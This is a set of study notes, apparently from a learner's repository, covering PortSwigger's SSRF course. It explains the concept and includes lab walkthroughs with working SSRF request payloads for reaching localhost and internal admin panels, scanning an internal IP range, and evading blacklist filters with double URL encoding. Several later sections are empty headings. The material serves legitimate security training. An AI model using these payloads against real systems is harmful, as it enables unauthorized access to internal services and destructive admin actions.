# Server-Side Request Forgery (SSRF) Attacks — PortSwigger Web Security Academy

[🇮🇩 Read in Bahasa Indonesia](ssrf-id.md)

﷽

## What is SSRF?

![Server-Side Request Forgery](images/overview/ssrf.png)

Server-side request forgery is a web security vulnerability that allows an attacker to cause the server-side application to make requests to an unintended location.

In a typical SSRF attack, the attacker might cause the server to make a connection to internal-only services within the organization's infrastructure. In other case, they may be able to force the server to connect to arbitrary external systems. This could leak sensitive data, such as authorization credentials.

## What is the impact of SSRF attacks?

A successful SSRF attack can often result in unauthorized actions or access to data within the organization. This can be in the vulnerable application, or on other back-end systems that the application can communicate with. In some situations, the SSRF vulnerability might allow an attacker to perform arbitrary command execution.

An SSRF exploit that causes connections to external third-party systems might result in malicious onward attacks. These can appear to orginate from the organization hosting the vulnerable application.

## Common SSRF attacks

SSRF attacks often exploit trust relationships to escalate an attack from the vulnerable application and perform unauthorized actions. These trust relationships might extist in relation to the server, or in relation to other back-end systems within the same organization.

### SSRF attacks against the server

In an SSRF attack against the server, the attacker causes the application to make an HTTP request back to server that is hosting the application, via its loopback network interface. This typically involves supplying a URL with a hostname like `127.0.0.1` (a reserved IP address that points to the loopback adapter) or `localhost` (a commonly used name for the same adapter).

For example, imagine a shopping application that lets the user view whether an item in stock in a particular store. To provide the stock information, the application must query various back-end REST APIs. It does this by passing the URL to the relevant back-end API endpoint via a front-end HTTP request. When a user views the stock status for an item, their browser makes the following request:

```
POST /product/stock HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

stockApi=http://stock.weliketoshop.net:8080/product/stock/check%3FproductId%3D6%26storeId%3D1
```
This causes the server to maek a request to the specified URL, retrieve the stock status, and return this to the user.

In this example, an attacker can modify the request to specify a URL local to the server:

```
POST /product/stock HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

stockApi=http://localhost/admin
```
The server fetches the contents of the `/admin` URL and returns it to the user. An attacker can visit the `/admin` URL, but the administrative functionality is normally only accessible to authenticated users. This means an attacker won't see anything of interest. However, if the request to the `/admin` URL comes from the local machine, the normal access controls are bypassed. The application grants full access to the administrative functionality, because the request appears to origate from a trusted location.

### SSRF attacks against the server - Continued

Why do applications behave in this way, and implicity trust requests that come from the local machine? This can arise for various reasons:

- The access control check might be implemented in a different component that sits in front of the application server. When a connection in made back to the server, the check is bypassed.
- For disaster recovery purposes, the application might allow administrative access without logging in, to any user coming from the local machine. This provides a way for an administrator to recover the system if they lose their credentials. This assumes that only a fully trusted user would come directly from the server.
- The administrative interface might listen on a different port number to the main application, and might not be reachable directly by users.

These kind of trust relationships, where requests originating from the local machine are handled differently than ordinary requests, often make SSRF into a critcal vulnerability.

##### Lab: Basic SSRF against the local server

This lab has a stock check which fetches data from an internal system.

<details>
<summary>Lab details, screenshots & walkthrough 0.1</summary>

To solve the lab, change the stock check URL to access the admin interface at `http://localhost/admin` and delete the user `carlos`

**Screenshots:**

![Stock check result](images/lab-0.1-basic-ssrf-against-local-server/02-stock-check-result.png)

![Intercepted stock request](images/lab-0.1-basic-ssrf-against-local-server/03-intercept-stock-request.png)

![Original stock API request](images/lab-0.1-basic-ssrf-against-local-server/04-original-stock-api-request.png)

![Localhost test](images/lab-0.1-basic-ssrf-against-local-server/05-test-localhost.png)

![Localhost request in Burp](images/lab-0.1-basic-ssrf-against-local-server/06-localhost-request-in-burp.png)

![Show response in browser](images/lab-0.1-basic-ssrf-against-local-server/07-show-response-in-browser.png)

![Admin access restriction](images/lab-0.1-basic-ssrf-against-local-server/08-admin-access-restriction.png)

![Direct admin request](images/lab-0.1-basic-ssrf-against-local-server/09-direct-admin-request-401.png)

![Unauthorized admin response](images/lab-0.1-basic-ssrf-against-local-server/10-admin-unauthorized-response.png)

![SSRF access to admin panel](images/lab-0.1-basic-ssrf-against-local-server/11-ssrf-access-admin-panel.png)

![Admin user list](images/lab-0.1-basic-ssrf-against-local-server/12-admin-user-list.png)

![Admin response in browser](images/lab-0.1-basic-ssrf-against-local-server/13-admin-response-in-browser.png)

![Admin panel users](images/lab-0.1-basic-ssrf-against-local-server/14-admin-panel-users.png)

![Direct admin restriction](images/lab-0.1-basic-ssrf-against-local-server/15-direct-admin-restriction.png)

![Carlos deletion endpoint](images/lab-0.1-basic-ssrf-against-local-server/16-carlos-delete-endpoint.png)

![Direct deletion request](images/lab-0.1-basic-ssrf-against-local-server/17-direct-delete-request-401.png)

![SSRF deletion request](images/lab-0.1-basic-ssrf-against-local-server/18-ssrf-delete-request.png)

![Lab solved](images/lab-0.1-basic-ssrf-against-local-server/19-lab-solved.png)


##### Tutorial

1. Open a product page and click **Check stock**.
2. Intercept `POST /product/stock` in Burp Suite and locate the `stockApi` parameter.
3. Set `stockApi=http://localhost/admin` and send the request to access the admin panel.
4. Find the deletion endpoint for `carlos`: `/admin/delete?username=carlos`.
5. Set `stockApi=http://localhost/admin/delete?username=carlos` and send the request.
6. Verify the response: `User deleted successfully!` The lab is solved.

##### Reference

<details>
<summary>1. SSRF - Lab #1 Basic SSRF against the local server — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=lMxCQcktifs
Purpose: This application's stock check feature is vulnerable to SSRF. To solve the lab, we change the stock check URL to access the admin interface at http://localhost/admin and delete the user carlos.

</details>

<details>
<summary>2. Server Side Request Forgery - SSRF. What is it? How does it work? by z3nsh3ll</summary>

Video: https://www.youtube.com/watch?v=4oXH8qRqDPQ
Purpose: What is it? How does it work? We'll demonstrate a basic SSRF attack against the local server. In other words, we'll manipulate the server into attacking itself.  
</details>

<details>
<summary>3. Basic SSRF against the local server — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=yblAc0upHC4
Purpose: This video shows the lab solution of "Basic SSRF against the local server" from Web Security Academy (Portswigger)

</details>

</details>

### SSRF attacks against other back-end systems

In some cases, the application server is able to interact with back-end systems that are not directly reachable by users. These systems often have non-routable private IP addresses. The back-end systems are normally protected by the network topology, so they often have a weaker security posture. In many cases, internal back-end systems contain sensitive functionality that can be accessed without authentication by anyone who is able to interact with the systems.

In the previous example, imagine there is an administrative interface at the back-end URL `http://192.168.0.68/admin`. An attacker can submit the following request to exploit the SSRF vulnerability, and access the administrative interface:

```
POST /product/stock HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

stockApi=http://192.168.0.68/admin
```

##### Lab: Basic SSRF against another back-end system

This lab has a stock check feature which fetches data from an internal system.

<details>
<summary>Lab details, screenshots & walkthrough 0.2</summary>

To solve the lab, use the stock check functionality to scan the internal `192.168.0.X` range for admin interface on port `8080`, then use it to delete the use `carlos`.

**Screenshots:**

![Product page - Check stock](images/lab-0.2-basic-ssrf-against-another-back-end-system/01-product-check-stock.png)

![Intercepted stock request](images/lab-0.2-basic-ssrf-against-another-back-end-system/02-intercept-post-product-stock.png)

![Original stock API request](images/lab-0.2-basic-ssrf-against-another-back-end-system/03-repeater-original-request-200.png)

![Localhost test](images/lab-0.2-basic-ssrf-against-another-back-end-system/04-localhost-test-500.png)

![192.168.0.1 admin test](images/lab-0.2-basic-ssrf-against-another-back-end-system/05-test-192-168-0-1-admin-400.png)

![Intruder scan setup](images/lab-0.2-basic-ssrf-against-another-back-end-system/06-intruder-scan-192-168-0-x-8080.png)

![Intruder result - payload 48 admin panel](images/lab-0.2-basic-ssrf-against-another-back-end-system/07-intruder-result-payload-48-admin-panel.png)

![Show response in browser](images/lab-0.2-basic-ssrf-against-another-back-end-system/08-burp-show-response-in-browser.png)

![Delete request in browser history](images/lab-0.2-basic-ssrf-against-another-back-end-system/09-browser-delete-request-line.png)

![SSRF deletion request](images/lab-0.2-basic-ssrf-against-another-back-end-system/10-ssrf-delete-carlos-302.png)

![Lab solved](images/lab-0.2-basic-ssrf-against-another-back-end-system/11-lab-solved.png)

##### Tutorial

1. Open a product page and click **Check stock**.
2. Intercept `POST /product/stock` in Burp Suite and locate the `stockApi` parameter (original value points to `http://192.168.0.1:8080/product/stock/check?productId=1&storeId=1`).
3. Test `stockApi=http://127.0.0.1` → `500` "Could not connect to external stock check service" (no admin interface on localhost).
4. Test `stockApi=http://192.168.0.1:8080/admin` → `400` "Missing parameter".
5. Send the request to Burp Intruder and scan the internal range: Sniper attack, Numbers payload in the last octet of `stockApi=http://192.168.0.X:8080/admin`.
6. Payload `48` returns `200` with the admin panel — the admin interface is at `http://192.168.0.48:8080/admin`.
7. Find the deletion endpoint for `carlos`: `/admin/delete?username=carlos`.
8. Set `stockApi=http://192.168.0.48:8080/admin/delete?username=carlos` and send the request → `302` redirect back to `/admin`.
9. Verify the lab banner: "Congratulations, you solved the lab!"

##### Reference

<details>
<summary>4. SSRF - Lab #2 Basic SSRF against another back-end system — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=t4Hrq7TCTPU
Purpose: This application's stock check feature is vulnerable to SSRF. To solve the lab, we use the stock check functionality to scan the internal 192.168.0.X range for an admin interface on port 8080, then use it to delete the user carlos.

</details>

<details>
<summary>5. How To Search For SSRF! By Intigriti</summary>

Video: https://www.youtube.com/watch?v=Ku6CK3Aes8Y
Purpose: Learn how to find server-side request forgery (SSRF) vulnerabilities. We are going to have a look at what to look out for in HTTP requests. After that, we demonstrate one possible attack scenario (including Burp Suite Intruder) that you can use in your daily arsenal!  
</details>

<details>
<summary>6. Basic SSRF against another back end system (Video solution) — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=Y26I3blLTdk
Purpose: This video shows the lab solution of "Basic SSRF against another back end system" from Web Security Academy (Portswigger)

</details>

</details>

## Circumventing common SSRF defenses

It is common to see applications containing SSRF behaviour together with defenses aimed at preventing malicious exploitation. Often, these defenses can be circumvented.

### SSRF with blacklist-based input filters

Some applications block containing hostsnames like `127.0.0.1` and `localhost`, or sensitive URLs like `/admin`. In this situation, you can often circumvent the filter using the following techniques:

- Use an alternative IP representation of `127.0.0.1`, such as `2130706433`, `017700000001`, `127.1`
- Register your own domain name that resolves to `127.0.0.1`. You can use `spoofed.burpcollaborator.net` for this purpose.
- Obfuscate blocked strings using URL encoding or case variation.
- Provide a URL that you control, which redirect to the target URL. Try using different redirect codes, as well as different protocols for the target URL. For example, switching from an `http:` to `https:` URL during the redirect has been shown to bypass some anti-SSRF filters.

##### Lab: SSRF with blacklist-based input filter

This lab has a stock check feature which fetches data from an internal system.

<details>
<summary>Lab details, screenshots & walkthrough 0.3</summary>

To solve the lab, change the stock URL to access the admin interface at `http://localhost/admin` and delete the user `carlos`.

The developer has deployed two weak anti-SSRF defenses that you will need to bypass.

**Screenshots:**

![Product page - Check stock](images/lab-0.3-ssrf-with-blacklist-based-input-filter/01-product-check-stock.png)

![Intercepted stock request](images/lab-0.3-ssrf-with-blacklist-based-input-filter/02-intercept-post-product-stock.png)

![Original stock API request](images/lab-0.3-ssrf-with-blacklist-based-input-filter/03-repeater-original-request-200.png)

![Localhost blocked](images/lab-0.3-ssrf-with-blacklist-based-input-filter/04-localhost-blocked-400.png)

![Double-encode k - localhost root](images/lab-0.3-ssrf-with-blacklist-based-input-filter/05-double-encode-h-localhost-root.png)

![Double-encode h - admin still blocked](images/lab-0.3-ssrf-with-blacklist-based-input-filter/06-double-encode-h-admin-blocked-400.png)

![Double-encode localhost and admin - admin panel](images/lab-0.3-ssrf-with-blacklist-based-input-filter/07-double-encode-localhost-admin-panel.png)

![Show response in browser](images/lab-0.3-ssrf-with-blacklist-based-input-filter/08-burp-show-response-in-browser.png)

![Admin access restriction](images/lab-0.3-ssrf-with-blacklist-based-input-filter/09-direct-admin-restriction.png)

![SSRF deletion request](images/lab-0.3-ssrf-with-blacklist-based-input-filter/10-ssrf-delete-carlos-302.png)

![Lab solved](images/lab-0.3-ssrf-with-blacklist-based-input-filter/11-lab-solved.png)

##### Tutorials

1. Open a product page and click **Check stock**.
2. Intercept `POST /product/stock` in Burp Suite and locate the `stockApi` parameter (original value points to `http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`).
3. Test `stockApi=http://localhost/` → `400` "External stock check blocked for security reasons" (blacklist defense is active).
4. Bypass the `localhost` string with double URL encoding, e.g. `http://Local%2568ost/` (`%256B` → `%6B` → `k`) — homepage is fetched.
5. Test `http://local%2568ost/admin/` (`%2568` → `%68` → `h`) → still `400` blocked.
6. Double-encode the `a` in `admin` too: `http://Local%2568ost/%2561dmin/` (`%2561` → `%61` → `a`) → admin panel returned.
7. Find the deletion endpoint for `carlos` and apply the same encoding: `stockApi=http://Local%2568ost/%2561dmin/delete?username=carlos` → `302` redirect back to `/admin`.
8. Verify the lab banner: "Congratulations, you solved the lab!"

##### Reference

<details>
<summary>7. SSRF - Lab #3 Basic SSRF with blacklist-based input filter — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=vO0EqpX6PCQ
Purpose: This application's stock check feature is vulnerable to SSRF. The developer has deployed two weak anti-SSRF defenses that will need to be bypassed. To solve the lab, we bypass the defenses and change the stock check URL to access the admin interface at http://localhost/admin and delete the user carlos.

</details>

<details>
<summary>8. How to Circumvent SSRF Protection! By Intigriti</summary>

Video: https://www.youtube.com/watch?v=YGyEH3qDtWg
Purpose:  Learn how to find server-side request forgery (SSRF) vulnerabilities. We are going to have a look at what to look out for in HTTP requests. After that, we demonstrate how we can circumvent an existing SSRF protection in place by the application.
</details>

<details>
<summary>9. Basic SSRF with blacklist based input filter (Video solution) — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=y_lq8mfUwcs
Purpose: This video shows the lab solution of "SSRF with blacklist based input filter" from Web Security Academy (Portswigger)

</details>

</details>

### SSRF with whitelist-based input filters



### Bypassing SSRF filters via open redirection

##### Lab: SSRF with filter bypass via open redirection vulnerability

## Blind SSRF vulnerabilities

### What is the impact of blind SSRF vulnerabilities?

### How to find and exploit blind SSRF vulnerabilities

### How to find and exploit blind SSRF vulnerabilities - Continued

##### Lab: Blind SSRF with out-of-band detection

## Finding hidden attack surface for SSRF vulnerabilities

### Partial URLs in requests

### URLs within data formats

### SSRF via the Referer header

## Well done! You've completed Server-Side Request Forgery (SSRF).

**Server-Side Request Forgery (SSRF)**

This learning path covers Server-Side Request Forgery (SSRF), including common SSRF attacks against local servers and other back-end systems, bypassing SSRF defenses, exploiting blind SSRF vulnerabilities, and discovering hidden attack surfaces.

[PortSwigger – Server-Side Request Forgery (SSRF) Learning Path](https://portswigger.net/web-security/learning-paths/ssrf-attacks)

**Status:** Completed ✓